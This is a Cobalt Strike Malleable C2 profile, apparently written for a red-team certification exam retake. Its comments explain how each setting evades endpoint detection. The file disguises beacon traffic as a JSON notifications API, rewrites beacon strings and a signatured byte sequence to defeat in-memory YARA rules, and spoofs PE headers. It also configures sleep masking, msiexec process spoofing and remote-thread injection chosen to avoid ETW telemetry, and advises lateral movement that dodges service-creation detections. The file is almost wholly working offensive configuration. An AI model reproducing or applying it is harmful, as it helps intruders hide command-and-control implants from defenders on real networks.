# CRTL retake profile
#
# Replaces default.profile (the stock Google Analytics profile).
# Built from that profile, the two sample profiles, and RTO II modules
# 4 (static signatures), 5 (memory obfuscation) and 6 (quickfire OPSEC).
#
# What default.profile did that the exam marked:
#   stage.sleep_mask "false" and an empty transform-obfuscate block.
#   No stage/post-ex strrep at all. In-memory YARA still sees
#   beacon.dll, ReflectiveLoader, "%s as %s\%s: %d" and the x64 prologue.
#   process-inject.execute led with ObfSetThreadContext and SetThreadContext.
#   That is NtSetContextThread. Obfuscating the call does not hide it from
#   ETW-TI / thread-context telemetry (RTO II, EDR telemetry).
#
# What this profile deliberately does not change:
#   Remote allocation stays VirtualAllocEx, startrwx false, userwx false.
#   That combination already passed "Suspicious Remote Memory Allocation".
#   amsi_disable stays false. The built-in patch is itself a signature;
#   RTO II says to patch AMSI yourself.
#   No PrependLoader, BeaconGate, indirect syscalls, or drip-loading.
#   Those are version-specific and change behaviour the exam already passed.
#
# What no profile can fix:
#   "Suspicious Service ImagePath" is jump psexec / psexec64 writing
#   \\target\ADMIN$\file.exe. See the note at the bottom.
#
# Before the exam:  ./c2lint crtl-retake.profile
# Prefer stageless payloads. host_stage is on only so a staged payload
# still works; staged beacons are an extra chance to catch the DLL.

set sample_name "CRTL retake";
set host_stage "true";
set sleeptime "10000";
set jitter "37";
set data_jitter "64";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";

# Legacy injection switches. process-inject.execute is what Beacon actually
# walks, but these must agree with it. hijack_remote_thread true suspends the
# sacrificial process and repoints its primary thread with SetThreadContext,
# which is the check that scored 0.
set create_remote_thread "true";
set hijack_remote_thread "false";

# Not Winsock2\CatalogChangeListener (default.profile and both samples) and
# not the product defaults (msagent_##, status_##, MSSE-###-server).
set pipename "Local\\DeviceSync-####-##";
set pipename_stager "Local\\DeviceSetup-####-##";

http-config {
    set trust_x_forwarded_for "false";
}

http-get {
    set uri "/api/v1/notifications /api/v1/notifications/poll /api/v1/status";

    client {
        header "Accept" "application/json, text/plain, */*";
        header "Accept-Language" "en-US,en;q=0.8";
        header "Accept-Encoding" "gzip, deflate, br";

        metadata {
            base64url;
            prepend "session=";
            append "; region=us";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "Cache-Control" "no-store, no-cache, must-revalidate";
        header "Pragma" "no-cache";
        header "Connection" "keep-alive";
        header "X-Content-Type-Options" "nosniff";

        output {
            base64url;
            prepend "{\"data\":\"";
            append "\",\"ok\":true}";
            print;
        }
    }
}

http-post {
    set uri "/api/v1/notifications/ack /api/v1/telemetry";
    set verb "POST";

    client {
        header "Accept" "application/json, text/plain, */*";
        header "Accept-Language" "en-US,en;q=0.8";
        header "Content-Type" "application/json; charset=utf-8";

        id {
            base64url;
            prepend "sid-";
            header "X-Request-Id";
        }

        output {
            base64url;
            prepend "{\"payload\":\"";
            append "\"}";
            print;
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "Cache-Control" "no-store, no-cache, must-revalidate";
        header "Connection" "keep-alive";
        header "X-Content-Type-Options" "nosniff";

        output {
            base64url;
            prepend "{\"status\":\"ok\",\"ts\":\"";
            append "\"}";
            print;
        }
    }
}

http-stager {
    set uri_x86 "/api/v1/bootstrap/x86";
    set uri_x64 "/api/v1/bootstrap/x64";

    client {
        header "Accept" "*/*";
        header "Accept-Language" "en-US,en;q=0.8";
        header "Connection" "close";
    }

    server {
        header "Content-Type" "application/octet-stream";
        header "Connection" "close";
        header "Cache-Control" "no-store";
    }
}

stage {
    set allocator "VirtualAlloc";
    set userwx "false";
    set cleanup "true";
    set sleep_mask "true";
    set stomppe "true";
    set obfuscate "true";
    set smartinject "true";

    # Header cloned only as a label. stomppe wipes MZ/PE/e_lfanew after load,
    # so a memory scanner should not see a PE in the Beacon allocation.
    # magic_mz must not be "MZ...": scanners key on the two bytes.
    set name "dbghelp.dll";
    set checksum "0";
    set compile_time "14 Nov 2024 09:17:42";
    set magic_mz_x86 "RZXE";
    set magic_mz_x64 "QZNE";
    set magic_pe "EA";

    # Obfuscates the DLL at rest (file / stager). This is not sleep masking.
    # Sleep masking is sleep_mask above, and it only helps while Beacon is
    # actually asleep. Do not sit at sleep 0.
    transform-obfuscate {
        lznt1;
        xor "32";
    }

    transform-x86 {
        strrep "ReflectiveLoader" "InitializeWorker";
        strrep "beacon.x64.dll" "cfgmgr.x64.dll";
        strrep "beacon.dll" "cfgmgr.dll";
        strrep "%s as %s\\%s: %d" "%s - %s\\%s (%d)";
        strrep "%02d/%02d/%02d" "%02d/%02d/%04d";
        strrep "This program cannot be run in DOS mode" "";
    }

    transform-x64 {
        strrep "ReflectiveLoader" "InitializeWorker";
        strrep "beacon.x64.dll" "cfgmgr.x64.dll";
        strrep "beacon.dll" "cfgmgr.dll";
        strrep "%s as %s\\%s: %d" "%s - %s\\%s (%d)";
        strrep "%02d/%02d/%02d" "%02d/%02d/%04d";
        strrep "This program cannot be run in DOS mode" "";

        # Elastic / community rule Windows_Trojan_CobaltStrike_663fc95d.
        # Same length, one immediate changed (0x8000 -> 0x8001), which is
        # what RTO II module 4 does in BEACON_RDLL_GENERATE. If a stageless
        # beacon dies on first check-in, delete this single line and re-lint.
        strrep "\x48\x89\x5C\x24\x08\x57\x48\x83\xEC\x20\x48\x8B\x59\x10\x48\x8B\xF9\x48\x8B\x49\x08\xFF\x17\x33\xD2\x41\xB8\x00\x80\x00\x00" "\x48\x89\x5C\x24\x08\x57\x48\x83\xEC\x20\x48\x8B\x59\x10\x48\x8B\xF9\x48\x8B\x49\x08\xFF\x17\x33\xD2\x41\xB8\x01\x80\x00\x00";
    }

    # Module stomping (wwanmm.dll or similar) would back Beacon with a real
    # image, but the DLL has to exist on disk and not already be loaded.
    # It is absent on a lot of Server SKUs, and a missing module means the
    # beacon never starts. Sleep mask + stomppe + strrep is the failure you
    # actually got. Uncomment only after checking the DLL is on the target:
    # set module_x86 "wwanmm.dll";
    # set module_x64 "wwanmm.dll";
}

post-ex {
    # runas.exe is not a process that loads clr.dll or the WMI provider, and
    # it exits as soon as it runs. RTO II quickfire OPSEC: pick a binary that
    # legitimately loads those DLLs, and give it a normal command line.
    # %windir% is expanded by Beacon. sysnative is correct for spawnto_x64.
    set spawnto_x86 "%windir%\\syswow64\\msiexec.exe /i foo.msi /quiet";
    set spawnto_x64 "%windir%\\sysnative\\msiexec.exe /i foo.msi /quiet";

    set pipename "Local\\DeviceSync-####-##";
    set obfuscate "true";
    set smartinject "true";
    set amsi_disable "false";
    set cleanup "true";
    set keylogger "GetAsyncKeyState";

    transform-x86 {
        strrep "ReflectiveLoader" "InitializeWorker";
        strrep "invokeassembly.x64.dll" "hostassembly.x64.dll";
        strrep "invokeassembly.dll" "hostassembly.dll";
        strrep "powershell.x64.dll" "taskhostex.x64.dll";
        strrep "powershell.dll" "taskhostex.dll";
        strrep "w/hr" "err";
    }

    transform-x64 {
        strrep "ReflectiveLoader" "InitializeWorker";
        strrep "invokeassembly.x64.dll" "hostassembly.x64.dll";
        strrep "invokeassembly.dll" "hostassembly.dll";
        strrep "powershell.x64.dll" "taskhostex.x64.dll";
        strrep "powershell.dll" "taskhostex.dll";
        strrep "w/hr" "err";

        strrepex "Hashdump" "[-] no results." "";
        strrepex "PortScanner" "Scanner module is complete" "";
        strrepex "Keylogger" "=======" "";
    }
}

process-inject {
    # Kept aligned with the check you passed. Do not flip these to true.
    set allocator "VirtualAllocEx";
    set startrwx "false";
    set userwx "false";
    set min_alloc "16384";

    # Prepend is executed. These are multi-byte NOPs on x86 and x64, not junk.
    transform-x86 {
        prepend "\x90\x66\x90\x0f\x1f\x00\x0f\x1f\x40\x00\x66\x0f\x1f\x44\x00\x00";
    }

    transform-x64 {
        prepend "\x90\x66\x90\x0f\x1f\x00\x0f\x1f\x40\x00\x66\x0f\x1f\x44\x00\x00";
    }

    # Beacon walks this list and uses the first technique that works.
    # default.profile tried ObfSetThreadContext first, so the later
    # CreateRemoteThread line never ran. Do not add SetThreadContext,
    # ObfSetThreadContext, or "module!function+0xNN" back. The offset form
    # still suspends the thread and calls NtSetContextThread; that is the
    # same ETW-TI event. Do not add NtQueueApcThread-s either: early-bird
    # injection is a suspended process, and "Spawned Processes" is a check
    # you currently pass.
    #
    # Tradeoff: CreateRemoteThread's start address is the private allocation,
    # not a module export. If a retake flags threads starting in unbacked
    # memory, fix that in a process inject kit (module stomp or a threadpool
    # callback), not by turning context hijacking back on. RTO II module 6.
    execute {
        CreateRemoteThread;
        RtlCreateUserThread;
    }
}

# ---------------------------------------------------------------------------
# Service ImagePath (the other 0) is not a profile setting.
#
# jump psexec and jump psexec64 create a service whose binPath is
# \\target\ADMIN$\<random>.exe. That is the detection, and Malleable C2
# cannot retarget it. RTO II module 7:
#   - do not use jump psexec / psexec64
#   - upload a payload somewhere normal (System32, Program Files), then
#     remote-exec psexec against that local path, and delete it after
#   - or use a BOF that changes an existing service to a local System32
#     path (SCShell-style), rather than creating one with a UNC path
# The service executable is also the payload that does remote injection, so
# the process-inject block above is what that hop will run.
#
# If you are loading the Crystal Palace UDRL from module 4, stage.strrep and
# post-ex.strrep are NOT applied. Do the same replacements in
# BEACON_RDLL_GENERATE and POSTEX_RDLL_GENERATE (strrep_pad), and keep the
# Sleep hook from module 5. sleep_mask in this profile only covers the
# stock loader.
# ---------------------------------------------------------------------------
